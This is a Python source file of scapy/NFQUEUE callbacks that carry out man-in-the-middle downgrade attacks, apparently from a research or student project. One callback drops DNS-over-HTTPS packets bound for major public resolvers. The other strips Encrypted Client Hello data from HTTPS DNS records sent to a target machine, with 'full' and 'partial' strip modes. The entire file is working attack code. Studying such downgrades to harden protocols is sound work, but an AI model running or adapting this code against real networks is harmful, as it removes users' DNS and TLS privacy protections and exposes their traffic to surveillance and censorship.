#All NFQUEUE Callback Functions:

#General Libraries:
import random
from scapy.all import IP,DNS,UDP

#Helper Functions:
from helper_functs.ECHstripIM import ECHstrimIMAttack


# General References: [DNSScapy]

def noDoHAttackCallback(victimIP,victimType,attackProb): #this is the callback function for DoH; it is called once at bind time and returns the actual handler that NFQUEUE invokes every time a packet matches our DoH iptables rule
    def noDoHAttackCallbackFunc(rawDoHpacket):
        randomProb=random.random() #generate a random number between 0 and 1 to compare against the attack probability
        isAttackOn=(randomProb<attackProb)

        if (isAttackOn==False):
            rawDoHpacket.accept()
            return
        
        parsedDoHpacket=IP(rawDoHpacket.get_payload()) #rebuild the raw packet bytes NFQUEUE handed us into a scapy IP packet we can inspect

        #extract vicim's IP (source IP) and the resolver's IP (destination IP)
        parsedDoHpacketSrc=parsedDoHpacket.src
        parsedDoHpacketDest=parsedDoHpacket.dst

        if (parsedDoHpacketSrc==victimIP):
            victimMachine=f"{victimType} Victim ({parsedDoHpacketSrc})"
        else:
            victimMachine=f"Unknown Victim ({parsedDoHpacketSrc})"

        if ((parsedDoHpacketDest=="1.1.1.1")or(parsedDoHpacketDest=="1.0.0.1")):
            resolver=f"Cloudflare ({parsedDoHpacketDest})"
        elif ((parsedDoHpacketDest=="8.8.8.8")or(parsedDoHpacketDest=="8.8.4.4")):
            resolver=f"Google Public DNS ({parsedDoHpacketDest})"
        elif ((parsedDoHpacketDest=="9.9.9.9")or(parsedDoHpacketDest=="149.112.112.112")):
            resolver=f"Quad9 ({parsedDoHpacketDest})"
        elif ((parsedDoHpacketDest=="94.140.14.14")or(parsedDoHpacketDest=="94.140.15.15")):
            resolver=f"AdGuard DNS ({parsedDoHpacketDest})"
        elif ((parsedDoHpacketDest=="185.222.222.222")or(parsedDoHpacketDest=="45.11.45.11")):
            resolver=f"DNS.SB ({parsedDoHpacketDest})"
        elif ((parsedDoHpacketDest=="162.159.61.3")or(parsedDoHpacketDest=="172.64.41.3")):
            resolver=f"Trusted Recursive Resolver (TRR) for Chrome ({parsedDoHpacketDest})"
        elif ((parsedDoHpacketDest=="162.159.61.4")or(parsedDoHpacketDest=="172.64.41.4")):
            resolver=f"Trusted Recursive Resolver (TRR) for Firfox ({parsedDoHpacketDest})"
        else:
            resolver=f"Unknown Resolver ({parsedDoHpacketDest})"

        rawDoHpacket.drop()

        print(f">>> Successfully dropped a DoH packet from {victimMachine} heading toward {resolver}!")

    return noDoHAttackCallbackFunc

def echDowngradeCallback(attackMode, attackScale, victimIP, victimType, attackProb): #Reference: [DNSManipulation] + Help from AI with try/except as it was causing errors
    def echDowngradeCallbackFunc(rawDNSpacket):

        randomProb=random.random() #generate a random number between 0 and 1 to compare against the attack probability
        isAttackOn=(randomProb<attackProb)

        if (isAttackOn==False):
            rawDNSpacket.accept()
            return

        try:
            
            parsedDNSpacket=IP(rawDNSpacket.get_payload())

            parsedDNSpayload=parsedDNSpacket[DNS]

            DNSqueryFlag=parsedDNSpayload.qr

            if (DNSqueryFlag!=1):  
                rawDNSpacket.accept()
                return

            resolverIP=parsedDNSpacket.src
            victimAddr=parsedDNSpacket.dst
            if (victimAddr==victimIP):
                victimMachine=f"{victimType} Victim ({victimAddr})"
            else:
                victimMachine=f"Unknown Victim ({victimAddr})"

            DNSnswerCnt=parsedDNSpayload.ancount

            isRebuildNeeded = False
            isOneStripDone=False
            ECHstrippedCnt=0
            httpsRecordCnt=0
            for i in range(DNSnswerCnt):  
                answerRecord=parsedDNSpayload.an[i]

                if (answerRecord.type==65):
                    httpsRecordCnt+=1

                    if ((attackScale=="b")and(isOneStripDone==True)):
                        continue

                    isTampered=ECHstrimIMAttack(answerRecord)

                    if (isTampered==True):
                        isRebuildNeeded=True
                        isOneStripDone=True
                        ECHstrippedCnt+=1

            if (isRebuildNeeded==True): 
                del parsedDNSpacket[IP].len
                del parsedDNSpacket[IP].chksum
                del parsedDNSpacket[UDP].len
                del parsedDNSpacket[UDP].chksum
                rawDNSpacket.set_payload(bytes(parsedDNSpacket))

                if (attackScale=="a"):
                    print(f">>> [FULL STRIP] Successfully removed ECH from {ECHstrippedCnt} of {httpsRecordCnt} HTTPS record(s) sent to {victimMachine} from resolver ({resolverIP})!")
                else:
                    print(f">>> [PARTIAL STRIP] Successfully removed ECH from 1 of {httpsRecordCnt} HTTPS record(s) sent to {victimMachine} from resolver ({resolverIP})!")
            
            
        except Exception:
            pass

        rawDNSpacket.accept()

    return echDowngradeCallbackFunc
